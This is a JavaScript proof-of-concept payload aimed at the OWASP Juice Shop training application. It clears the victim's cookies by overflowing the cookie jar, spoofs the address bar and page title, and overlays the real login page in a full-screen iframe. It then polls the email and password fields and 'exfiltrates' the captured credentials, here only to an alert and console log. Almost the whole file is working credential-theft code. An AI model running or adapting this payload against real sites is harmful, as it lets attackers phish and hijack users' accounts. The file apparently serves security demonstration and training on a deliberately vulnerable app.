function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  // GET HTML ELEMENTS FROM PAGE TO REMOVE
  //   OVERLAY BACKGROUND
  const background = document.getElementsByClassName('cdk-overlay-container');
  //   COOKIE CONSENT POPUP
  const cookieConsentPopupDiv = document.getElementsByTagName('div');
  const cookieConsentPopup = cookieConsentPopupDiv[0].getAttribute('aria-label');
  // [CASE] ELEMENTS NOT PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  if ((background.length == 0) && (cookieConsentPopup == null)) {
    displayLogMsg('NO DOM ELEMENTS TO REMOVE IN PAGE');
    return;
  }
  // [CASE] ELEMENTS PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  else {
    // ATTEMPT TO REMOVE ELEMENT - BACKGROUND
    if (background.length > 0) {
      displayLogMsg('REMOVING DOM ELEMENT - BACKGROUND');
      background[0].remove();
      backgroundDeleted = true;
    }
    // ATTEMPT TO REMOVE ELEMENT - POPUP
    if (cookieConsentPopup != null) {
      displayLogMsg('REMOVING DOM ELEMENT - COOKIE CONSENT POPUP');
      cookieConsentPopupDiv[0].remove();
      cookieConsentPopupDeleted = true;
    }
    // CHECK STATUS
    if ((!backgroundDeleted) || (!cookieConsentPopupDeleted)) {
      displayLogMsg('DOM ELEMENTS NOT DELETED => REPEATING CHECK');
      setTimeout(() => {
        checkDom();
      }, 10);
    } else {
      displayLogMsg('DOM ELEMENTS DELETED');
      return;
    }
  }
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // CLEAR COOKIE JAR - DISCONNECTS VICTIM USER FROM WEB APPLICATION (IF AUTHENTICATED; CLIENT-SIDE ONLY)
  cookieJarOverflow();
  displayLogMsg('JUICE SHOP SESSION COOKIE NAME: ' + juiceShopSessionCookieName)
  // SET COOKIES
  //   DISABLE FURTHER POPUPS - WELCOME BANNER
  setCookie('welcomebanner_status', 'dismiss', '/', 1440, '');
  displayLogMsg('WELCOME BANNER POPUPS DISABLED');
  //   DISABLE FURTHER POPUPS - CONSENT COOKIE
  setCookie('cookieconsent_status', 'dismiss', '/', 1440, '');
  displayLogMsg('COOKIE CONSENT POPUPS DISABLED');
  return;
}
function cookieJarOverflow() {
  const cookieJarLimit = 400;   // ADJUST, IF REQUIRED
  let cookiePostfixValid = '=a;';
  const cookiePostfixInvalid = '=a; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  if (location.protocol == 'https:') {
    cookiePostfixValid += ' Secure';
  }
  function fillCookieJar(inputCookieJarLimit, inputCookiePostfix) {
    for(let index=0; index<inputCookieJarLimit; index++) {
      document.cookie = 'cookie' + index + inputCookiePostfix;
    }
  }
  fillCookieJar(cookieJarLimit, cookiePostfixValid);
  fillCookieJar(cookieJarLimit, cookiePostfixInvalid);
  displayLogMsg('COOKIE JAR EMPTIED => GAINED UNAUTHENTICATED CONTEXT');
}
function setCookie(inputCookieName, inputCookieValue, inputCookiePath, inputCookieExpiryMinutes, inputCookiePostfix) {
  const cookieExpiry = new Date(+ new Date() + inputCookieExpiryMinutes * 60 * 1000);
  document.cookie = inputCookieName + '=' + inputCookieValue + '; path=' + inputCookiePath + '; expires=' + cookieExpiry.toUTCString() + ';' + inputCookiePostfix;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET LOGIN PAGE TITLE
  getUriTitle(juiceShopUriPathLogin)
    .then(result => {
      juiceShopUriLoginTitle = result;
      displayLogMsg('Login title: ' + juiceShopUriLoginTitle);
    })
    .then(result => {
      // SET WINDOW ADDRESS BAR TO LOGIN PAGE URI
      window.history.replaceState(null, null, juiceShopUriLogin);
      displayLogMsg('SET WINDOW ADDRESS BAR TO LOGIN PAGE URI');
      // SET WINDOW TITLE TO LOGIN PAGE TITLE
      window.top.document.title = juiceShopUriLoginTitle;
      displayLogMsg('SET WINDOW TITLE TO LOGIN PAGE TITLE');
      // LOAD LOGIN PAGE IN FULL SCREEN IFRAME
      addIframeToCurrPage();
    });
}
async function getUriTitle(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text())
    .then(body => new DOMParser().parseFromString(body, 'text/html').title);
}
function addIframeToCurrPage() {
  const ifr = document.createElement('iframe');
  ifr.id = ifrId;
  ifr.setAttribute('src', juiceShopUriLogin);
  ifr.style.position = 'fixed';
  ifr.style.zIndex = '101';
  ifr.style.left = '0px';
  ifr.style.top = '0px';
  ifr.style.width = '100%';
  ifr.style.height = '100%';
  ifr.style.border = '0';
  document.body.appendChild(ifr);
  displayLogMsg('CURRENT PAGE LAID OVER WITH LOGIN PAGE VIA IFRAME');
  // ADD EVENTLISTENER
  //   TRIGGER ONCE IFRAME FULLY LOADED
  ifr.addEventListener('load', () => {
    let iframePreviousUri = '';
    const observer = new MutationObserver(() => {
      let iframeCurrentUri = ifr.contentDocument.location.href;
      // [CASE] URI WITHIN IFRAME CHANGED (NOTE: NOT SRC, BUT LOCATION.HREF)
      if (iframeCurrentUri !== iframePreviousUri) {
        // SET PARENT WINDOW ADDRESS BAR TO CURRENT URI OF IFRAME
        window.history.replaceState(null, null, iframeCurrentUri);
        displayLogMsg('CONTENT UPDATE - URI: ' + iframeCurrentUri);
        // SET PARENT WINDOW TITLE TO CURRENT TITLE OF IFRAME
        getUriTitle(iframeCurrentUri)
          .then(result => {
            window.top.document.title = result;
            displayLogMsg('CONTENT UPDATE - TITLE: ' + result);
          });
        // [CASE] INTERVAL MONITOR EXISTS
        if (intervalMonitor) {
          // STOP INTERVAL FROM REPEATING
          clearInterval(intervalMonitor);
          intervalMonitor = null;
          displayLogMsg('STOPPED TO MONITOR USER ACTIVITY - UNAUTHENTICATED/AUTHENTICATED');
        }
        // [CASE] USER IS NOT LOGGED IN
        if (!isUserLoggedIn) {
          // [CASE] POST-AUTHENTICATION SESSION COOKIE CREATED (I.E. USER JUST SUCCESSFULLY LOGGED IN)
          if (doesCookieExist(juiceShopSessionCookieName)) {
            // SET USER STATUS TO LOGGED IN
            isUserLoggedIn = true;
            displayLogMsg('USER SUCCESSFULLY LOGGED IN');
            // EXFILTRATE CREDENTIALS
            exfilCreds();
          }
          // [CASE] CURRENT URI OF IFRAME IS LOGIN PAGE
          if (iframeCurrentUri.split('?')[0] == juiceShopUriLogin) {
            displayLogMsg('USER IS NOT LOGGED IN AND CURRENT URI OF IFRAME IS LOGIN PAGE');
            // KEEP MONITORING USER LOGIN INPUT ACTIVITY
            displayLogMsg('STARTING TO MONITOR USER ACTIVITY - UNAUTHENTICATED');
            intervalMonitor = setInterval(() => {
              // GET HTML CONTENT OF IFRAME
              let ifrHtml = ifr.contentDocument;
              // [CASE] HTML OF IFRAME EXISTS (I.E. PAGE SUCCESSFULLY LOADED IN WEB BROWSER WITHIN IFRAME)
              if (ifrHtml) {
                getLoginCreds(ifrHtml);
              }
            }, 100);
          }
        }
        // [CASE] USER IS LOGGED IN
        else {
          displayLogMsg('USER IS LOGGED IN');
          // KEEP MONITORING USER LOGOUT ACTIVITY
          displayLogMsg('STARTING TO MONITOR USER ACTIVITY - AUTHENTICATED');
          intervalMonitor = setInterval(() => {
            // [CASE] USER IS LOGGED IN AND POST-AUTHENTICATION SESSION COOKIE DELETED/DOES NOT EXIST (I.E. USER JUST SUCCESSFULLY LOGGED OUT)
            if ((isUserLoggedIn) && (!doesCookieExist(juiceShopSessionCookieName))) {
              // SET USER STATUS TO LOGGED OUT
              isUserLoggedIn = false;
              displayLogMsg('USER SUCCESSFULLY LOGGED OUT');
            }
          }, 100);
        }
      }
      iframePreviousUri = iframeCurrentUri;
    });
    const config = { subtree: true, childList: true };
    // START OBSERVING CHANGES IN IFRAME'S DOM
    observer.observe(ifr.contentDocument, config);
  });
}
function doesCookieExist(inputCookieName) {
  const cookieExists = (document.cookie.indexOf(inputCookieName) !== -1);
  return cookieExists;
}
async function getLoginCreds(inputIfrHtml) {
  // [CASE] HTML ELEMENTS WITH USERNAME AND PASSWORD FIELDS EXIST IN IFRAME
  if ((inputIfrHtml.getElementById(usernameElementId)) && (inputIfrHtml.getElementById(passwordElementId))) {
    // GET STOLEN USERNAME
    stolenUsername = inputIfrHtml.getElementById(usernameElementId).value;
    // GET STOLEN PASSWORD
    stolenPassword = inputIfrHtml.getElementById(passwordElementId).value;
  }
  return;
}
async function exfilCreds() {
  displayLogMsg('EXFILTRATING CREDS: ' + stolenUsername + ':' + stolenPassword);
  alert('PHISHED JUICE SHOP CREDENTIALS:\n   Username: ' + stolenUsername + '\n   Password: ' + stolenPassword);
}
// HARDCODED VALUES
const juiceShopUriPathLogin = '/#/login';
const juiceShopUriLogin = window.location.protocol + '//' + window.location.hostname + juiceShopUriPathLogin;
const juiceShopSessionCookieName = 'token';
let juiceShopUriLoginTitle = '';
const ifrId = 'loginifr';
let usernameElementId = 'email';
let passwordElementId = 'password';
let stolenUsername = '';
let stolenPassword = '';
let isUserLoggedIn = false;
let intervalMonitor = null;
let backgroundDeleted = false;
let cookieConsentPopupDeleted = false;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
